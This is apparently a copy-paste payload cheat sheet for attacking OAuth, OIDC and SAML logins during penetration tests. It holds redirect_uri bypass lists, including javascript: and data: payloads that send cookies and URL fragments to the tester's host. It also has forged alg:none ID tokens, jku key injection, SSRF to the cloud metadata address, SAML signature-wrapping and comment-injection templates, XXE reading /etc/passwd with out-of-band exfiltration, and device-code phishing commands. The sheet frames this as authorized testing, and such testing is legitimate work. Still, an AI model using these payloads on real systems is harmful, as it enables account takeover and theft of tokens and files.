# Payloads & Cheat Sheet

Copy-paste arsenal for OAuth/OIDC/SAML testing. Replace `‹YOUR-HOST›` with your collaborator,
`‹target›`/`‹C›` with the target values, and use your **own** test accounts/IdP. Fuzz with a
**unique marker per payload** so a hit tells you which one worked. Legend: `‹…›` placeholder
· `⚑` gotcha. Cross-refs: techniques `03`, OIDC `04`, SAML `05`.

---

## `redirect_uri` bypass test list (spray against `/authorize`)

```
https://client.example/callback                         (baseline — confirm the valid one)
https://client.example/callback/../../‹YOUR-HOST›
https://client.example/callback/%2e%2e%2f%2e%2e%2f@‹YOUR-HOST›
https://client.example.‹YOUR-HOST›/callback             (suffix)
https://attacker.client.example/callback                (prefix/subdomain)
https://client.example@‹YOUR-HOST›/callback             (@ userinfo)
https://‹YOUR-HOST›#@client.example/callback
https://‹YOUR-HOST›%23@client.example
https://client.example%2f@‹YOUR-HOST›
https://client.example%252f..%252f@‹YOUR-HOST›          (double-encode)
https://client.example%00.‹YOUR-HOST›                   (null)
https://client.example%E3%80%82‹YOUR-HOST›              (ideographic dot)
https://client.example\@‹YOUR-HOST›                     (backslash)
https:/\‹YOUR-HOST›
http://localhost:‹port›/callback
http://127.0.0.1.‹YOUR-HOST›/callback
https://clientXexample/callback                         (unescaped-dot regex)
https://evil-client.example/callback                    (missing ^ anchor)
https://client.example/callback?x=&redirect_uri=https://‹YOUR-HOST›   (HPP)
https://client.example/open-redirect?url=https://‹YOUR-HOST›          (allowlisted open redirect)
javascript:fetch('//‹YOUR-HOST›/?c='+document.cookie)
data:text/html,<script>top.location='//‹YOUR-HOST›/?'+location.hash</script>
```
⚑ Also fuzz `post_logout_redirect_uri`, SAML `RelayState`, and the **client's own** callback
`returnTo`/`next`/`redirect`/`url` params with the same list.

## Parameter-tampering quick hits (`/authorize`)

```
&prompt=none                                 silent issuance if session exists
&response_type=token                         downgrade to implicit (token in fragment)
&response_type=code%20id_token%20token       upgrade to hybrid (front-channel token to substitute)
&response_mode=fragment                      move artifact to fragment
&response_mode=web_message                   read via postMessage (weak targetOrigin)
&scope=openid%20email%20offline_access%20admin%20read:all   scope escalation
&code_challenge_method=plain&code_challenge=‹you-know-verifier›   PKCE plain downgrade
(remove &code_challenge entirely)            PKCE stripping — then redeem w/o verifier
&state=                                      empty / omit → test CSRF binding
&nonce=                                      empty / omit → test id_token replay binding
```

## `state` / `nonce` binding tests

```
1. Complete a flow; capture  ...callback?code=X&state=Y
2. Replay that exact callback in a fresh/incognito session  → logs in?  ⇒ state unbound (C5)
3. Replay with state=WRONG                                   → logs in?  ⇒ state not verified (C3)
4. Omit state on /authorize; deliver attacker-code callback to victim → forced linking (C1/G3)
5. OIDC: strip nonce; replay a captured id_token             → accepted? ⇒ nonce not required (E4)
```

---

## OIDC `id_token` forgery stubs (full mechanics in `../jwt`)

**`alg:none`** (header.claims with empty signature):
```
eyJhbGciOiJub25lIn0.eyJzdWIiOiJ2aWN0aW0iLCJlbWFpbCI6InZpY3RpbUB0YXJnZXQiLCJlbWFpbF92ZXJpZmllZCI6dHJ1ZSwiYXVkIjoiQyIsImlzcyI6Imh0dHBzOi8vb3AifQ.
```
decodes to `{"alg":"none"}` · `{"sub":"victim","email":"victim@target","email_verified":true,"aud":"C","iss":"https://op"}`

**`jku` to your JWKS** (sign with your matching RSA private key):
```json
header: {"alg":"RS256","kid":"k1","jku":"https://‹YOUR-HOST›/jwks.json"}
```
Serve at `https://‹YOUR-HOST›/jwks.json`:
```json
{"keys":[{"kty":"RSA","kid":"k1","use":"sig","n":"‹your-modulus›","e":"AQAB"}]}
```

**HS/RS confusion** — see `../jwt` (sign RS256 token as HS256 with the OP's public key as the
HMAC secret).

**`request_uri` / dynamic-registration SSRF:**
```
/authorize?client_id=‹C›&request_uri=http://169.254.169.254/latest/meta-data/
POST /register {"redirect_uris":["https://‹YOUR-HOST›/cb"],"jwks_uri":"http://169.254.169.254/","logo_uri":"http://127.0.0.1:‹port›/"}
```

**Discovery recon:**
```
GET /.well-known/openid-configuration        → read *_endpoint, id_token_signing_alg_values_supported (none/HS256?), registration_endpoint
GET /.well-known/oauth-authorization-server
```

---

## SAML payloads

**Decode / re-encode:**
```bash
echo '‹SAMLResponse›' | base64 -d | xmllint --format -                 # inspect (POST binding)
cat edited.xml | perl -MMIME::Base64 -0777 -ne 'print encode_base64($_,"")'   # re-encode for POST
# redirect binding is deflate(raw)+base64+urlencode
```

**Signature exclusion** — delete the whole block, edit NameID:
```xml
<saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">admin@‹target›</saml:NameID>
<!-- ensure NO <ds:Signature> remains anywhere -->
```

**XSW3 (forged sibling before signed)** skeleton:
```xml
<samlp:Response ID="_r" Destination="https://sp/acs">
  <saml:Assertion ID="_evil" IssueInstant="‹now›" Version="2.0">
    <saml:Issuer>https://idp</saml:Issuer>
    <saml:Subject><saml:NameID>admin@‹target›</saml:NameID>
      <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml:SubjectConfirmationData Recipient="https://sp/acs" NotOnOrAfter="‹+5m›"/>
      </saml:SubjectConfirmation></saml:Subject>
    <saml:Conditions NotBefore="‹now-5m›" NotOnOrAfter="‹now+5m›">
      <saml:AudienceRestriction><saml:Audience>https://sp/entityid</saml:Audience></saml:AudienceRestriction>
    </saml:Conditions>
    <saml:AuthnStatement AuthnInstant="‹now›"><saml:AuthnContext>
      <saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef>
    </saml:AuthnContext></saml:AuthnStatement>
  </saml:Assertion>
  <saml:Assertion ID="_orig"><!-- ORIGINAL signed assertion, verbatim, Signature intact -->
    ... <ds:Signature><ds:SignedInfo><ds:Reference URI="#_orig">...</ds:Reference></ds:SignedInfo>...</ds:Signature>
  </saml:Assertion>
</samlp:Response>
```
⚑ Let **SAML Raider** auto-generate XSW1–XSW8 from the captured response rather than hand-building
all eight.

**Comment injection** (valid sig, lie about NameID):
```xml
<saml:NameID>admin@‹target›<!---->.attacker@evil</saml:NameID>
<saml:NameID>admin<!---->@‹target›</saml:NameID>
```

**XXE in SAMLResponse** (→`../xxe`):
```xml
<?xml version="1.0"?>
<!DOCTYPE samlp:Response [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<samlp:Response>...<saml:NameID>&xxe;</saml:NameID>...</samlp:Response>
<!-- OOB: <!ENTITY % r SYSTEM "http://‹YOUR-HOST›/e.dtd"> %r; -->
```

**Self-signed re-sign (key confusion)** — generate a cert, re-sign, swap KeyInfo:
```bash
openssl req -x509 -newkey rsa:2048 -keyout k.pem -out c.pem -days 1 -nodes -subj "/CN=idp"
# then use SAML Raider "Send Certificate" + re-sign, or xmlsec1:
xmlsec1 --sign --privkey-pem k.pem --output signed.xml template.xml
```

---

## Device-code phishing (your own two accounts)

```bash
# 1. attacker device starts the flow
curl -s https://as/devicecode -d client_id=‹KNOWN›&scope=openid    # → device_code, user_code, verification_uri
# 2. victim (your 2nd account) approves user_code at verification_uri
# 3. attacker polls for tokens
curl -s https://as/token -d grant_type=urn:ietf:params:oauth:grant-type:device_code \
     -d device_code=‹DEVICE_CODE› -d client_id=‹KNOWN›
```

---

## Curated external resources

- [PortSwigger OAuth labs & cheat sheet](https://portswigger.net/web-security/oauth)
- [PayloadsAllTheThings → OAuth](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/OAuth%20Misconfiguration)
  and [SAML Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SAML%20Injection)
- [HackTricks OAuth→ATO](https://book.hacktricks.xyz/pentesting-web/oauth-to-account-takeover)
  & [SAML attacks](https://book.hacktricks.xyz/pentesting-web/saml-attacks)
- [RFC 9700 OAuth Security BCP](https://www.rfc-editor.org/rfc/rfc9700) ·
  [OIDC Core](https://openid.net/specs/openid-connect-core-1_0.html)
- JWT forging: the adjacent **`../jwt`** skill (`alg:none`, HS/RS confusion, `kid`/`jwk`/`jku`).

> ⚑ A payload that "works" in a scanner still needs a manual proof that you hold a *session* as
> the forged/victim identity. Keep all activity in scope, use your own IdP/collaborator, and
> respect program rate limits.
